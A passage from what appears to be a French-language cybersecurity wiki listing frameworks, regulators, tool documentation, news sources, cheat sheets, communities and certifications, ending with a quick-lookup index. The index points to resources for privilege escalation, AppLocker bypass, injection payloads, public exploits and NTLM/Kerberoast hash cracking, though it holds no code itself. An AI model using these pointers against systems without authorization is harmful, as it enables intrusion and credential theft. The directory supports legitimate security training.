| IDENTIFY | Inventaire des actifs, évaluation des risques |
| PROTECT | Contrôles préventifs |
| DETECT | Surveillance et détection |
| RESPOND | Réponse aux incidents |
| RECOVER | Reprise après incident |

**Ressources NIST connexes :**

| Publication | URL | Description |
|------------|-----|-------------|
| NIST SP 800-53 | https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final | Contrôles de sécurité (800+ contrôles) |
| NIST SP 800-61 | https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final | Guide de réponse à incident |
| NIST SP 800-115 | https://csrc.nist.gov/publications/detail/sp/800-115/final | Guide des tests de pénétration |
| NIST SP 800-137 | — | Surveillance continue |

---

### CIS Controls
**https://www.cisecurity.org/controls**

18 contrôles prioritaires pour la défense cyber. Pragmatiques et orientés implémentation.

**Les 18 CIS Controls v8 :**

| # | Contrôle |
|---|---------|
| 1 | Inventaire des actifs matériels |
| 2 | Inventaire des actifs logiciels |
| 3 | Protection des données |
| 4 | Configuration sécurisée |
| 5 | Gestion des comptes |
| 6 | Gestion des accès |
| 7 | Gestion continue des vulnérabilités |
| 8 | Gestion des journaux d'audit |
| 9 | Protection des emails et navigateurs |
| 10 | Défenses contre les malwares |
| 11 | Récupération des données |
| 12 | Gestion de l'infrastructure réseau |
| 13 | Surveillance et défense réseau |
| 14 | Sensibilisation et formation |
| 15 | Gestion des fournisseurs de services |
| 16 | Sécurité des applications |
| 17 | Gestion de la réponse à incident |
| 18 | Tests de pénétration |

**CIS Benchmarks :** https://www.cisecurity.org/cis-benchmarks/
Guides de hardening pour Windows, Linux, macOS, navigateurs, bases de données, cloud. Référence absolue en audit de configuration.

---

### Portails réglementaires

| Organisme | URL | Périmètre |
|----------|-----|----------|
| CNIL | https://www.cnil.fr | RGPD, données personnelles (France) |
| ENISA | https://www.enisa.europa.eu | Agence européenne cybersécurité |
| CERT-FR | https://www.cert.ssi.gouv.fr | Alertes et avis de l'ANSSI |
| Légifrance — LPM | https://www.legifrance.gouv.fr | Texte de loi LPM |
| EUR-Lex — NIS2 | https://eur-lex.europa.eu | Texte officiel directive NIS2 |
| EUR-Lex — DORA | https://eur-lex.europa.eu | Texte officiel règlement DORA |

---

## 10. Documentation officielle des outils

### Outils offensifs

| Outil | Documentation |
|-------|--------------|
| Metasploit | https://docs.metasploit.com |
| Burp Suite | https://portswigger.net/burp/documentation |
| Nmap | https://nmap.org/book/man.html |
| Wireshark | https://www.wireshark.org/docs/ |
| Nikto | https://cirt.net/Nikto2 |
| Sqlmap | https://sqlmap.org |
| Gobuster / Feroxbuster | GitHub respectifs |
| Hydra | https://github.com/vanhauser-thc/thc-hydra |
| John the Ripper | https://www.openwall.com/john/ |
| Responder | https://github.com/lgandx/Responder |
| BloodHound | https://bloodhound.readthedocs.io |
| CrackMapExec | https://www.crackmapexec.wiki |
| Mimikatz | https://github.com/gentilkiwi/mimikatz/wiki |

### Outils défensifs & analyse

| Outil | Documentation |
|-------|--------------|
| Splunk | https://docs.splunk.com |
| Elastic Security | https://www.elastic.co/guide/en/security |
| Suricata | https://suricata.readthedocs.io |
| Zeek | https://docs.zeek.org |
| Wazuh | https://documentation.wazuh.com |
| TheHive | https://docs.thehive-project.org |
| Velociraptor | https://docs.velociraptor.app |
| YARA | https://yara.readthedocs.io |

### Outils OSINT & Recon

| Outil | Documentation |
|-------|--------------|
| Nessus | https://docs.tenable.com/nessus/ |
| OpenVAS | https://docs.greenbone.net |
| Amass | https://github.com/owasp-amass/amass/wiki |
| Recon-ng | https://github.com/lanmaster53/recon-ng/wiki |
| SpiderFoot | https://www.spiderfoot.net/documentation/ |

---

## 11. Veille & Actualité

### Médias et blogs techniques

| Source | URL | Type |
|--------|-----|------|
| The Hacker News | https://thehackernews.com | Actualité cyber quotidienne |
| Bleeping Computer | https://www.bleepingcomputer.com | Actualité + vulnérabilités + malware |
| Krebs on Security | https://krebsonsecurity.com | Investigations approfondies |
| Schneier on Security | https://www.schneier.com | Analyse et politique de sécurité |
| Dark Reading | https://www.darkreading.com | Actualité professionnelle |
| SecurityWeek | https://www.securityweek.com | Actualité entreprise |
| Naked Security (Sophos) | https://nakedsecurity.sophos.com | Vulgarisation + actualité |
| ThreatPost | https://threatpost.com | Actualité vulnérabilités |
| CyberScoop | https://cyberscoop.com | Politique et actualité US/EU |
| LeMagIT (FR) | https://www.lemagit.fr/securite | Actualité cyber en français |
| Zataz (FR) | https://www.zataz.com | Actualité cyber francophone |

### Bulletins officiels à suivre

| Source | URL | Fréquence |
|--------|-----|----------|
| CERT-FR (ANSSI) | https://www.cert.ssi.gouv.fr | Quotidien |
| CISA Advisories | https://www.cisa.gov/news-events/cybersecurity-advisories | Régulier |
| Microsoft Security Update Guide | https://msrc.microsoft.com/update-guide/ | Patch Tuesday mensuel |
| Mozilla Security Advisories | https://www.mozilla.org/en-US/security/advisories/ | À chaque release |

### CVE Trending

| Source | URL | Description |
|--------|-----|-------------|
| CVE Trends | https://cvetrends.com | CVE les plus discutés sur Twitter/X |
| PoC in GitHub | https://github.com/nomi-sec/PoC-in-GitHub | PoC publics par CVE |
| EPSS (Exploit Prediction) | https://www.first.org/epss/ | Score de probabilité d'exploitation |

---

## 12. Cheatsheets & Quick References

### Collections de cheatsheets

| Ressource | URL | Description |
|----------|-----|-------------|
| **SecLists** | https://github.com/danielmiessler/SecLists | Wordlists (passwords, usernames, fuzzing, payloads) |
| **SANS Cheat Sheets** | https://www.sans.org/blog/the-ultimate-list-of-sans-cheat-sheets/ | Cheatsheets gratuites SANS |
| **Awesome Pentest** | https://github.com/enaqx/awesome-pentest | Curation de ressources pentest |
| **Awesome Hacking** | https://github.com/Hack-with-Github/Awesome-Hacking | Curation générale |
| **Red Teaming Toolkit** | https://github.com/infosecn1nja/Red-Teaming-Toolkit | Outils red team par catégorie |
| **Awesome Malware Analysis** | https://github.com/rshipp/awesome-malware-analysis | Ressources analyse malware |
| **Awesome Threat Intelligence** | https://github.com/hslatman/awesome-threat-intelligence | Ressources TI |

### Cheatsheets spécifiques par outil

| Outil | Cheatsheet |
|-------|-----------|
| Nmap | https://www.stationx.net/nmap-cheat-sheet/ |
| Metasploit | https://www.offensive-security.com/metasploit-unleashed/ |
| Netcat | https://www.sans.org/security-resources/sec560/netcat_cheat_sheet_v1.pdf |
| PowerShell | https://gist.github.com/jivoi/c354eaaf3019352ce32522f916c03d70 |
| Active Directory | https://github.com/S1ckB0y1337/Active-Directory-Exploitation-Cheat-Sheet |
| Windows PrivEsc | https://github.com/frizb/Windows-Privilege-Escalation |
| Linux PrivEsc | https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/ |
| SQL Injection | https://portswigger.net/web-security/sql-injection/cheat-sheet |
| XSS | https://portswigger.net/web-security/cross-site-scripting/cheat-sheet |

### Régex et patterns de détection

| Ressource | URL | Usage |
|----------|-----|-------|
| Regex101 | https://regex101.com | Test et debug de regex |
| CyberChef | https://gchq.github.io/CyberChef | Extraction par regex sur des données |
| Sigma Rules | https://github.com/SigmaHQ/sigma | Règles de détection SIEM universelles |
| YARA Rules (community) | https://github.com/Yara-Rules/rules | Règles YARA communautaires |

---

## 13. Communautés & Apprentissage

### Forums et Discord

| Communauté | URL | Type |
|-----------|-----|------|
| Reddit r/netsec | https://reddit.com/r/netsec | Actualité et recherche |
| Reddit r/AskNetsec | https://reddit.com/r/AskNetsec | Questions/réponses |
| Reddit r/hacking | https://reddit.com/r/hacking | Général |
| HTB Discord | Via Hack The Box | Aide CTF, labs |
| TryHackMe Discord | Via TryHackMe | Aide, write-ups |
| MISP Community | https://www.misp-project.org/community/ | TI |
| 0x00sec | https://0x00sec.org | Communauté offensive |

### Chaînes YouTube de référence

| Chaîne | URL | Spécialité |
|--------|-----|-----------|
| IppSec | https://www.youtube.com/c/ippsec | Write-ups HTB (la meilleure référence) |
| LiveOverflow | https://www.youtube.com/c/LiveOverflow | Exploitation, CTF |
| John Hammond | https://www.youtube.com/c/JohnHammond010 | CTF, malware, tools |
| TCM Security | https://www.youtube.com/c/TCMSecurityAcademy | Pentest, AD |
| David Bombal | https://www.youtube.com/c/DavidBombal | Réseau, éthique |
| NetworkChuck | https://www.youtube.com/c/NetworkChuck | Réseau, Linux |
| STÖK | https://www.youtube.com/c/STOKfredrik | Bug bounty |
| NahamSec | https://www.youtube.com/c/Nahamsec | Bug bounty, recon |
| Grant Collins | https://www.youtube.com/c/GrantCollinsYT | SOC, blue team |

### Cours et certifications recommandées

| Certification | Organisme | Niveau | Orientation |
|--------------|----------|--------|-------------|
| CC (Certified in Cybersecurity) | ISC² | Entrée | Généraliste |
| CompTIA Security+ | CompTIA | Junior | Généraliste |
| CompTIA PenTest+ | CompTIA | Intermédiaire | Offensif |
| CEH | EC-Council | Intermédiaire | Offensif |
| OSCP | Offensive Security | Intermédiaire+ | Pentest pratique |
| CRTP | Pentester Academy | Intermédiaire | Active Directory |
| PNPT | TCM Security | Intermédiaire | Pentest pratique |
| GPEN / GWAPT | SANS/GIAC | Avancé | Pentest |
| CISSP | ISC² | Expert | Management |
| ISO 27001 Lead Implementer | PECB/BSI | Intermédiaire | GRC |
| ISO 27001 Lead Auditor | PECB/BSI | Intermédiaire | Audit GRC |

---

## Index de recherche rapide

### "J'ai trouvé un SUID/sudo/capability sur Linux"
→ **GTFOBins** : https://gtfobins.github.io

### "J'ai un binaire Windows à exploiter / AppLocker à bypasser"
→ **LOLBAS** : https://lolbas-project.github.io

### "Je cherche un payload pour une injection"
→ **PayloadsAllTheThings** : https://github.com/swisskyrepo/PayloadsAllTheThings

### "Je cherche la technique d'un groupe APT ou d'une tactique"
→ **MITRE ATT&CK** : https://attack.mitre.org

### "Je dois analyser un hash / un binaire suspect"
→ **VirusTotal** : https://www.virustotal.com

### "Je cherche des appareils vulnérables exposés sur internet"
→ **Shodan** : https://www.shodan.io

### "Je dois encoder / décoder / chiffrer quelque chose rapidement"
→ **CyberChef** : https://gchq.github.io/CyberChef

### "Je cherche des sous-domaines ou des infos DNS"
→ **DNSdumpster** + **crt.sh** + **SecurityTrails**

### "Je cherche l'exploit public pour une CVE"
→ **Exploit-DB** : https://www.exploit-db.com / `searchsploit`

### "Je veux apprendre les vulnérabilités web avec des labs"
→ **PortSwigger Web Security Academy** : https://portswigger.net/web-security

### "Je veux pratiquer le pentest sur des machines"
→ **Hack The Box** : https://www.hackthebox.com
→ **TryHackMe** : https://www.tryhackme.com

### "Je cherche des wordlists ou des listes de fuzzing"
→ **SecLists** : https://github.com/danielmiessler/SecLists

### "Je dois auditer une configuration par rapport à un référentiel"
→ **CIS Benchmarks** : https://www.cisecurity.org/cis-benchmarks/

### "Je cherche les recommandations officielles françaises"
→ **ANSSI** : https://www.ssi.gouv.fr

### "Je dois cracker un hash NTLM / Kerberoast"
→ **Hashcat** + wordlist **RockYou** + rules **best64**

### "Je fais du forensics et je dois analyser un dump RAM"
→ **Volatility 3** : https://github.com/volatilityfoundation/volatility3

---

*Dernière mise à jour : mai 2026. Ce wiki est un document vivant à enrichir à chaque nouvelle ressource jugée pertinente.*
